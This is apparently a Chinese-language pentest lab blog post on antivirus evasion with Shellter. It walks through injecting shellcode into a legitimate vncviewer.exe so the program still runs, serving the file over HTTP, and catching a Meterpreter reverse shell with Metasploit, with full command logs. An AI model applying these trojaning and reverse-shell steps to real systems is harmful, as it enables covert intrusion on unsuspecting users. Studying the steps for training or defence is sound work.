---
layout: post
title: "AV Evasion with Shellter"
date: "2026-12-28"
author: "r3kind1e"
header-img: "img/post-bg-Penetration Testing Student.png"
catalog:    true
tags: 
    - Penetration Testing Professional
    - Resource Development & Initial Access
    - PowerShell for Pentesters
---

# PowerShell-Empire
[PowerShell-Empire](https://www.kali.org/tools/powershell-empire/)

# AV Evasion with Shellter
[Shellter](https://www.shellterproject.com/homepage/)

因为Shellter是32位程序，而Kali上默认只安装了wine64，所以我们需要先下载32位Wine:

```
sudo dpkg --add-architecture i386
sudo apt update
sudo apt install wine32:i386
```

我在终端直接执行wine32会卡住，所以改用wineconsole拉起独立控制台窗口。

```
WINEDEBUG=-all WINEPREFIX=/root/.wine32 wineconsole /usr/share/windows-resources/shellter/shellter.exe
```

然后我给它设了一个简短的命令别名，省去每次敲长命令：

```
echo 'alias shellter-win="WINEDEBUG=-all WINEPREFIX=/root/.wine32 wineconsole /usr/share/windows-resources/shellter/shellter.exe"' >> ~/.zshrc
source ~/.zshrc
```

以后随便切到一个目录，都可以运行`shellter-win` 弹出一个 `Shell7er` 独立黑框了。

进入`/usr/share/windows-binaries/`，将`vncviewer.exe`复制到`/root/Desktop/AVBypass/`，因为使用Shellter之后，会替换原来的exe文件，我们不希望这个情况发生。


![shellter1.png](/img/in-post/ine/shellter1.png)

Stealth Mode 的意思是你是否希望这个可执行文件保留原本的功能。比如我们把shellcode注入到vncviewer.exe里面，当我们运行注入后的exe文件时，vncviewer的功能正常运行，而shellcode也在后台执行。


![shellter2.png](/img/in-post/ine/shellter2.png)

我们也可以用msfvenom生成payload，然后在这里使用C (custom)。

```
┌──(root㉿kali)-[~/Desktop/AVBypass]
└─# pwd 
/root/Desktop/AVBypass
                                                                                                                    
┌──(root㉿kali)-[~/Desktop/AVBypass]
└─# ls -al
total 384
drwxr-xr-x 3 root root   4096 Dec 28 07:25 .
drwxr-xr-x 3 root root   4096 Dec 27 07:30 ..
drwxr-xr-x 3 root root   4096 Dec 28 04:49 Invoke-Obfuscation
-rw-r--r-- 1 root root    678 Dec 28 05:11 obfuscated.ps1
-rw-r--r-- 1 root root    505 Dec 28 05:03 shell.ps1
-rwxr-xr-x 1 root root 369152 Dec 28 07:42 vncviewer.exe
                                                                                                                    
┌──(root㉿kali)-[~/Desktop/AVBypass]
└─# python -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

```
┌──(root㉿kali)-[~/Desktop/AVBypass]
└─# msfconsole -q
msf > use multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
msf exploit(multi/handler) > set LHOST 192.168.202.128
LHOST => 192.168.202.128
msf exploit(multi/handler) > set LPORT 1234
LPORT => 1234
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on 192.168.202.128:1234 
```

在Windows的浏览器中下载注入后的vncview.exe并且执行。

![vncviewer.png](/img/in-post/ine/vncviewer.png)

```
┌──(root㉿kali)-[~/Desktop/AVBypass]
└─# python -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
192.168.202.129 - - [28/Dec/2026 07:50:50] "GET / HTTP/1.1" 200 -
192.168.202.129 - - [28/Dec/2026 07:50:52] "GET / HTTP/1.1" 200 -
192.168.202.129 - - [28/Dec/2026 07:50:55] "GET /vncviewer.exe HTTP/1.1" 200 -
```

```
┌──(root㉿kali)-[~/Desktop/AVBypass]
└─# msfconsole -q
msf > use multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
msf exploit(multi/handler) > set LHOST 192.168.202.128
LHOST => 192.168.202.128
msf exploit(multi/handler) > set LPORT 1234
LPORT => 1234
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on 192.168.202.128:1234 
[*] Sending stage (207039 bytes) to 192.168.202.129
[*] Meterpreter session 1 opened (192.168.202.128:1234 -> 192.168.202.129:50268) at 2026-12-28 07:51:53 -0500

meterpreter > sysinfo
Computer        : DESKTOP-UPKIHAQ
OS              : Windows 10 22H2+ (10.0 Build 19045).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x86/windows
meterpreter > getuid
Server username: DESKTOP-UPKIHAQ\Undertaker
meterpreter > 
```

